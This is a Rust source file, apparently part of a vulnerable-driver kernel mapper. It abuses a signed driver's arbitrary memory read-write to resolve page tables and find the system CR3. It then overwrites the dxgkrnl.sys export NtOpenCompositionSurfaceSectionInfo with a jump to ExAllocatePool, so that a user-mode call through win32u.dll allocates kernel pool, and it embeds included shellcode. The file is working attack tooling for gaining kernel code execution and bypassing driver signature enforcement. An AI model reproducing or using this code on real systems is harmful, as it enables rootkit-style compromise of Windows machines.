pub mod cr3;
pub mod module;

use std::arch::global_asm;
use std::io::Error;
use libloading::{Library, Symbol};
use ntapi::ntldr::RTL_PROCESS_MODULE_INFORMATION;
use peload_rs::backend::LoaderBackend;
use peload_rs::memory::MemoryProtect;
use winkernl_rs::memory::pagewalk::WalkErr;
use winkernl_rs::sys::POOL_TYPE;
use x86_64::{PhysAddr, VirtAddr};
use crate::driver::DeviceDriver;
use crate::DriverMap;
use crate::mapper::module::{get_all_modules, get_modules_with_modules};

pub enum TypeOfRw {
    Physical,
    Virtual,
}

pub enum MapErr<E> {
    InvalidPml4,
    InvalidPdpt,
    InvalidPd,
    InvalidPt,
    ReadError(E),
    WriteError(E),
    GetModule(Error),
    NotFindedCr3,
    ParsePe(goblin::error::Error),
    ReadFile(Error),
    NotFindedExport(String),
    AddressTooFar,
    AllocFailed,
    GetSymbol(String),
    LoadModule(libloading::Error),
}



impl<E> From<WalkErr<E>> for MapErr<E> {
    fn from(w: WalkErr<E>) -> Self {
        match w {
            WalkErr::ReadErr(e) => Self::ReadError(e),
            WalkErr::InvalidPml4(_) => Self::InvalidPml4,
            WalkErr::InvalidPdpt(_) => Self::InvalidPdpt,
            WalkErr::InvalidPde(_) => Self::InvalidPd,
            WalkErr::InvalidPte(_) => Self::InvalidPt,
        }
    }
}

#[derive(Clone)]
pub struct FuncHook {
    pub target_addr: VirtAddr,
    pub original_bytes: Vec<u8>,
}

pub struct VulnDriverMap<'a, T: DriverMap> {
    pub driver: &'a DeviceDriver,
    pub mapper: T,
    pub loaded: Vec<RTL_PROCESS_MODULE_INFORMATION>,
    func_hook: Option<FuncHook>,
    user32: Library,
    win32u: Library,
    cr3: Option<PhysAddr>
}




impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    fn raw_read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), T::E> {
        self.mapper.read_memory(self.driver, addr, buf)
    }

    fn raw_write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), T::E> {
        self.mapper.write_memory(self.driver, addr, buf)
    }

    pub fn read_memory(&mut self, va: VirtAddr, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_read_memory(phys.as_u64(), buf)
            }
            None => self.raw_read_memory(va.as_u64(), buf)
        }.map_err(MapErr::ReadError)
    }


    pub fn write_memory(&mut self, va: VirtAddr, buf: &[u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_write_memory(phys.as_u64(), buf)
            }
            None => self.raw_write_memory(va.as_u64(), buf)
        }.map_err(MapErr::WriteError)
    }


    pub fn init_set_tempo_hook(&mut self) -> Result<(), MapErr<T::E>> {
        self.loaded = get_all_modules().map_err(MapErr::GetModule)?;
        let func_name = "NtOpenCompositionSurfaceSectionInfo";
        let dgxkrnl = get_modules_with_modules("dxgkrnl.sys", &self.loaded).map_err(MapErr::GetModule)?;
        let file = std::fs::read(r"C:\Windows\System32\drivers\dxgkrnl.sys").map_err(MapErr::ReadError)?;
        let pe = goblin::pe::PE::parse(&file).map_err(MapErr::ParsePe)?;
        let exp_dgx = pe.exports.iter().find(|e| e.name.map(|p| p == func_name).unwrap_or(false)).ok_or(MapErr::NotFindedExport(func_name.into()))?;
        let target_addr = VirtAddr::new(exp_dgx.rva as u64 + dgxkrnl.ImageBase as u64);

        let mut original_bytes = vec![0u8; 6];
        self.read_memory(target_addr, &mut original_bytes)?;

        let func_name = "ExAllocatePool";
        let ntos = get_modules_with_modules("ntoskrnl.exe", &self.loaded).map_err(MapErr::GetModule)?;
        let file = std::fs::read(r"C:\Windows\System32\ntoskrnl.exe").map_err(MapErr::ReadError)?;
        let pe_ntos = goblin::pe::PE::parse(&file).map_err(MapErr::ParsePe)?;
        let exp_pool = pe_ntos.exports.iter().find(|e| e.name.map(|p| p == func_name).unwrap_or(false)).ok_or(MapErr::NotFindedExport(func_name.into()))?;
        let func_addr = VirtAddr::new(exp_pool.rva as u64 + ntos.ImageBase as u64);

        let next_insn = target_addr.as_u64() + 5;
        let rel = (func_addr.as_u64() as i64) - (next_insn as i64);

        let rel_32 = i32::try_from(rel).map_err(|_| MapErr::AddressTooFar)?;
        let rel_bytes = rel_32.to_le_bytes();

        let mut new_bytes = [0u8; 6];
        new_bytes[0] = 0xE9;
        new_bytes[1..5].copy_from_slice(&rel_bytes);
        new_bytes[5] = 0x90;
        self.write_memory(target_addr, &new_bytes)?;
        self.func_hook = Some(FuncHook { target_addr, original_bytes });
        Ok(())
    }


    pub fn call_hook_pool(&self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        let sym_name = "NtOpenCompositionSurfaceSectionInfo";
        unsafe {
            let ntopen: Symbol<extern "system" fn(POOL_TYPE, usize) -> u64> = self.win32u.get(sym_name).map_err(|_|MapErr::GetSymbol(sym_name.into()))?;
            let base = ntopen(pool_type, num_bytes);
            if base == 0 {
                return Err(MapErr::AllocFailed);
            }
            Ok(base)
        }
    }

    pub fn new(mapper: T, driver: &'a DeviceDriver) -> Result<Self, MapErr<T::E>> {
        let user32 = unsafe {Library::new("user32.dll").map_err(MapErr::LoadModule)?};
        let win32u = unsafe {Library::new("win32u.dll").map_err(MapErr::LoadModule)?};
        let mut this = Self { driver, mapper, cr3: None, loaded: Vec::new(), func_hook: None, user32, win32u };
        match T::TYPE_OF_RW {
            TypeOfRw::Virtual => {},
            TypeOfRw::Physical => {
                this.find_system_cr3_low_stub()?;
            },
        }
        this.init_set_tempo_hook()?;
       Ok(this)
    }
}


global_asm!(include_str!("shellcode.asm"));

unsafe extern "C" {
    pub fn handler();
    pub fn handler_size() -> u32;
}

impl<'a, T: DriverMap> Drop for VulnDriverMap<'a, T> {
    fn drop(&mut self) {
        if let Some(or) = self.func_hook.take() {
            match self.write_memory(or.target_addr, &or.original_bytes) {
                Ok(()) => {},
                Err(_) => panic!("failed to write memory : {:#x} - {:#x?}", or.target_addr, or.original_bytes),
            }
        }
    }
}



